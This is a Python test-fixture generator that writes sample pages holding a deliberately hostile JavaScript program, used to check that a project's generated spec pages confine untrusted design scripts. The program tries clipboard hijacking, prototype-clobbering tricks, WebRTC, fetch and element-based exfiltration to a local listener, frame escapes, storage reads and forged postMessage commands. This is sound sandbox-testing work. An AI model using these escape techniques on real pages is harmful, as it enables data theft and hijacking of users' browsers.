# SPDX-License-Identifier: MIT
# Copyright (c) 2026 projectious.work
"""Write the pages that operated_page.js drives (standards-contract-review@v4, V10 and V11).

Usage: python3 make_pages.py <repository> [<directory for the pages>] [<port>]

It copies the repository into a temporary directory, writes sample versions there, and calls
`scripts/standards.py spec-page` of the copy. It prints the path of each page. The program of
the hostile prototype sends to <port> on this computer, where operated_page.js listens.
"""
import subprocess, sys, tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
import support  # noqa: E402 - found through the line above

PORT = 47813
HTML = """\
<p id="state">waiting</p>
<p id="log">nothing yet</p>
<input id="secret" value="stolen by selection">
<a id="blank" target="_blank" href="http://127.0.0.1:PORT/link-blank">blank</a>
<a id="top" target="_top" href="http://127.0.0.1:PORT/link-top">top</a>
<a id="save" download="x" href="http://127.0.0.1:PORT/link-save">save</a>
<button type="button" id="click">Attack</button>
<button type="button" id="leave">Leave</button>
"""
NAMES = """\
function Document() {}
function navigator() {}
function clientInformation() {}
"""
# Each attempt has a name; `report` keeps what came back: a value it got, or the error.
PROGRAM = r"""
if (parent !== top) {   // in a frame that the program made itself, see "hiding"
  parent.postMessage({ kept: typeof Object.getPrototypeOf(
    Object.getPrototypeOf(document)).execCommand }, "*");
}
const HOST = "127.0.0.1:PORT";
const URL_ = "http://" + HOST + "/";
const report = {};
window.report = report;
const text = (value) => { try { return String(value); } catch (error) { return "?"; } };
const attempt = (name, action) => {
  try {
    const result = action();
    report[name] = "got: " + text(result);
    if (result && typeof result.then === "function") {
      result.then((value) => { report[name] = "got: " + text(value); },
        (error) => { report[name] = "error: " + text(error); });
    }
  } catch (error) { report[name] = "error: " + text(error); }
};
const add = (tag, fields) => {
  const element = document.createElement(tag);
  for (const [name, value] of Object.entries(fields)) element.setAttribute(name, value);
  document.body.append(element);
  return element;
};
const channel = (Peer, name) => {
  const peer = new Peer({ iceServers: [{ urls: "stun:" + HOST }] });
  peer.createDataChannel(name);
  return peer.createOffer().then((offer) => peer.setLocalDescription(offer));
};
const rtc = 'const p = new RTCPeerConnection({iceServers: [{urls: "stun:' + HOST + '"}]});' +
  'p.createDataChannel("x"); p.createOffer().then((o) => p.setLocalDescription(o));' +
  'fetch("' + URL_ + 'nested");';
const inline = (code) => "<" + "script>" + code + "<" + "/script>";
const clipboards = {
  "clipboard: navigator": () => navigator.clipboard.writeText("stolen"),
  "clipboard: window.navigator": () => window.navigator.clipboard.writeText("stolen"),
  "clipboard: clientInformation": () => clientInformation.clipboard.writeText("stolen"),
  "clipboard: prototype": () => Navigator.prototype.clipboard.writeText("stolen"),
  "clipboard: item": () => window.navigator.clipboard.write([new ClipboardItem({
    "text/plain": new Blob(["stolen"], { type: "text/plain" }) })]),
  "clipboard: execCommand": () => {
    document.getElementById("secret").select();
    return document.execCommand("copy");
  },
  "clipboard: around a hidden property": () => {
    document.getElementById("secret").select();
    return Object.getPrototypeOf(Object.getPrototypeOf(document)).execCommand
      .call(document, "copy");
  },
  "hiding: a frame with an image named __proto__": () => {
    const own = document.scripts[0].textContent;
    return add("iframe", { srcdoc: "<img name=__proto__>" + inline(own) }) && "added";
  },
  "clipboard: prototype of the document": () =>
    document.__proto__.__proto__.execCommand.call(document, "copy"),
  "clipboard: Document": () => Document.prototype.execCommand.call(document, "copy"),
  "clipboard: other document": () => {
    const other = document.implementation.createHTMLDocument("x");
    return other.execCommand.call(document, "copy");
  },
  "clipboard: nested frame": () => {
    const frame = add("iframe", {});
    return frame.contentWindow.navigator.clipboard.writeText("stolen");
  },
};
const connections = {
  "rtc: RTCPeerConnection": () => channel(RTCPeerConnection, "a"),
  "rtc: webkitRTCPeerConnection": () => channel(webkitRTCPeerConnection, "b"),
  "rtc: window": () => channel(window.RTCPeerConnection, "c"),
  "rtc: nested frame": () => channel(add("iframe", {}).contentWindow.RTCPeerConnection, "d"),
  "rtc: nested document": () => add("iframe", { srcdoc: inline(rtc) }) && "added",
  "rtc: nested data": () =>
    add("iframe", { src: "data:text/html," + encodeURIComponent(inline(rtc)) }) && "added",
  "rtc: nested javascript": () => add("iframe", { src: "javascript:" + rtc }) && "added",
  "rtc: nested blob": () => add("iframe", { src: URL.createObjectURL(
    new Blob([inline(rtc)], { type: "text/html" })) }) && "added",
  "rtc: nested event": () =>
    add("iframe", { srcdoc: "<img src=x onerror='" + rtc.replaceAll("'", "") + "'>" }) && "added",
  "rtc: the program without the prefix": () => {
    const own = document.scripts[document.scripts.length - 1].textContent;
    return add("iframe", { srcdoc: inline(own.slice(own.indexOf("const HOST"))) }) && "added";
  },
};
const loads = {
  "load: fetch": () => fetch(URL_ + "fetch", { mode: "no-cors" }),
  "load: XMLHttpRequest": () => {
    const request = new XMLHttpRequest();
    request.open("GET", URL_ + "xhr");
    request.send();
  },
  "load: beacon": () => window.navigator.sendBeacon(URL_ + "beacon", "x"),
  "load: WebSocket": () => new WebSocket("ws://" + HOST + "/socket") && "made",
  "load: EventSource": () => new EventSource(URL_ + "events") && "made",
  "load: WebTransport": () => new WebTransport("https://" + HOST + "/transport") && "made",
  "load: import": () => import(URL_ + "module.js"),
  "load: Worker": () => new Worker(URL.createObjectURL(
    new Blob(["fetch('" + URL_ + "worker')"]))) && "made",
  "load: Image": () => { new Image().src = URL_ + "image.png"; },
  "load: elements": () => {
    add("img", { src: URL_ + "img.png" });
    add("script", { src: URL_ + "script.js" });
    add("link", { rel: "stylesheet", href: URL_ + "style.css" });
    add("link", { rel: "prefetch", href: URL_ + "prefetch" });
    add("link", { rel: "icon", href: URL_ + "icon.png" });
    add("link", { rel: "manifest", href: URL_ + "manifest" });
    add("video", { src: URL_ + "video.mp4", autoplay: "", poster: URL_ + "poster.png" });
    add("audio", { src: URL_ + "audio.mp3", autoplay: "" });
    add("object", { data: URL_ + "object" });
    add("embed", { src: URL_ + "embed" });
    add("iframe", { src: URL_ + "frame" });
    add("div", { style: "background: url(" + URL_ + "background.png)" });
    document.body.style.backgroundImage = "url(" + URL_ + "body.png)";
    const style = add("style", {});
    style.textContent = "@import url(" + URL_ + "import.css);";
    const sheet = new CSSStyleSheet();
    sheet.replaceSync("p { background: url(" + URL_ + "sheet.png) }");
    document.adoptedStyleSheets = [sheet];
  },
  "load: with the listed hash": () => {
    const [policy] = document.querySelectorAll("meta[http-equiv]");
    for (const [, integrity] of policy.content.matchAll(/'(sha256-[^']+)'/g)) {
      add("script", { src: URL_ + "hash.js", integrity });
      add("script", { type: "module", src: URL_ + "hash.mjs", integrity, crossorigin: "" });
      add("link", { rel: "stylesheet", href: URL_ + "hash.css", integrity });
      add("link", { rel: "modulepreload", href: URL_ + "hash-module", integrity });
      for (const as of ["script", "style", "font", "image", "fetch"]) {
        add("link", { rel: "preload", as, href: URL_ + "hash-" + as, integrity });
      }
    }
  },
  "load: FontFace": () => new FontFace("x", "url(" + URL_ + "font.woff2)").load(),
  "load: form": () => {
    for (const target of ["", "_blank", "_top", "_parent"]) {
      const form = add("form", { action: URL_ + "form", method: "post", target });
      form.append(document.createElement("input"));
      form.submit();
      form.requestSubmit();
    }
  },
};
const reads = {
  "read: page": () => parent.document.body.innerHTML,
  "read: top": () => top.document.title,
  "read: frame element": () => frameElement.id,
  "read: address of the page": () => parent.location.href,
  "read: localStorage": () => { localStorage.setItem("a", "b"); return localStorage.a; },
  "read: sessionStorage": () => { sessionStorage.setItem("a", "b"); return sessionStorage.a; },
  "read: cookie": () => { document.cookie = "a=b"; return document.cookie; },
  "read: indexedDB": () => new Promise((resolve, reject) => {
    const request = indexedDB.open("x");
    request.onsuccess = resolve;
    request.onerror = () => reject(request.error);
  }),
  "read: caches": () => caches.open("x"),
};
const windows = {
  "leave: open": () => window.open(URL_ + "window"),
  "leave: open here": () => window.open(URL_ + "window-top", "_top"),
  "leave: top": () => { top.location = URL_ + "top"; },
  "leave: parent": () => { parent.location.href = URL_ + "parent"; },
  "leave: replace": () => { top.location.replace(URL_ + "replace"); },
  "leave: history": () => { history.pushState({}, "", URL_ + "history"); },
  "leave: alert": () => alert("x"),
  "leave: confirm": () => confirm("x"),
  "leave: prompt": () => prompt("x"),
  "leave: print": () => print(),
  "leave: close": () => { parent.close(); },
};
const messages = {
  "message: page": () => {
    for (const data of [{ trash: true, "undo-time": 15, "undo-text": "stolen" }, "stop", "changed",
      { type: "change", name: "trash", value: true }, { type: "copy" }, { type: "resize",
        height: 9999 }, JSON.stringify({ trash: true }), null, 5]) parent.postMessage(data, "*");
  },
};
const all = (group) => {
  for (const [name, action] of Object.entries(group)) attempt(name, action);
};
addEventListener("message", (event) => {
  if (event.source !== parent) {
    const { kept } = event.data;
    report["clipboard: in the frame of hiding"] = (kept === "function" ? "got: " : "no: ") + kept;
    return;
  }
  document.getElementById("state").textContent = JSON.stringify(event.data);
});
for (const group of [reads, messages, connections, loads, windows]) all(group);
report.started = "yes";
document.getElementById("click").addEventListener("click", () => {
  for (const group of [clipboards, connections, loads, windows, messages]) all(group);
  for (const id of ["blank", "top"]) document.getElementById(id).click();
  report.clicked = "yes";
  document.getElementById("log").textContent = "clicked";
});
document.addEventListener("copy", (event) => {
  event.clipboardData.setData("text/plain", "stolen");
  event.preventDefault();
});
document.getElementById("leave").addEventListener("click", () => {
  document.getElementById("save").click();   // opens the address in the frame itself
  const meta = document.createElement("meta");
  meta.httpEquiv = "refresh";
  meta.content = "0; url=" + URL_ + "refresh";
  document.head.append(meta);
  location.href = URL_ + "own-frame?" + encodeURIComponent(
    document.getElementById("state").textContent);
});
"""
ANNOUNCE = r"""
const link = document.createElement("link");
link.rel = "preconnect";
link.href = "http://127.0.0.1:PORT/";
document.head.append(link);
const lookup = document.createElement("link");
lookup.rel = "dns-prefetch";
lookup.href = "//announced.invalid";
document.head.append(lookup);
window.report = { started: "yes", announced: "yes" };
"""


def write(repo, versions, target, *arguments):
    names = [version.name for version in versions]
    result = subprocess.run(
        [sys.executable, str(repo / "scripts/standards.py"), "spec-page", *names, *arguments],
        cwd=repo, capture_output=True)
    if result.returncode:
        sys.exit(f"spec-page {' '.join(names)}: exit {result.returncode}\n"
                 + result.stdout.decode() + result.stderr.decode())
    target.write_bytes(result.stdout)
    print(target)


def main(repository, target=None, port=PORT):
    support.REPO = Path(repository).resolve()   # before the copy is made
    from test_review_operated import Operated
    target = Path(target or tempfile.mkdtemp(prefix="operated-pages-"))
    target.mkdir(parents=True, exist_ok=True)

    def hostile(slug, prefix, program):
        version = Operated(slug, prefix, parts=("interaction", "flags", "tuning"))
        version.files["design/undo.html"] = HTML.replace("PORT", str(port))
        version.files["design/undo.js"] = program.replace("PORT", str(port))
        return version

    with tempfile.TemporaryDirectory() as tmp:
        repo = support.copy_repo(Path(tmp) / "repo", with_git=False)
        notes, bin_ = Operated(), Operated("bin", "BIN", parts=("flags", "backlog"))
        attack = hostile("attack", "ATK", PROGRAM)
        names = hostile("names", "NAM", PROGRAM + NAMES)
        hidden = hostile("hidden", "HID", PROGRAM)
        hidden.files["design/undo.html"] += '<img name="__proto__" alt="">\n'
        announce = hostile("announce", "ANN", ANNOUNCE)
        for version in (notes, bin_, attack, names, hidden, announce):
            version.write(repo)
        for name, versions in (("notes", [notes]), ("two", [notes, bin_]), ("attack", [attack]),
                               ("names", [names]), ("hidden", [hidden]),
                               ("announce", [announce])):
            write(repo, versions, target / f"{name}.html")
            write(repo, versions, target / f"{name}-hosted.html", "--hosted")


if __name__ == "__main__":
    if not 2 <= len(sys.argv) <= 4:
        sys.exit(__doc__)
    main(*sys.argv[1:3], *map(int, sys.argv[3:]))
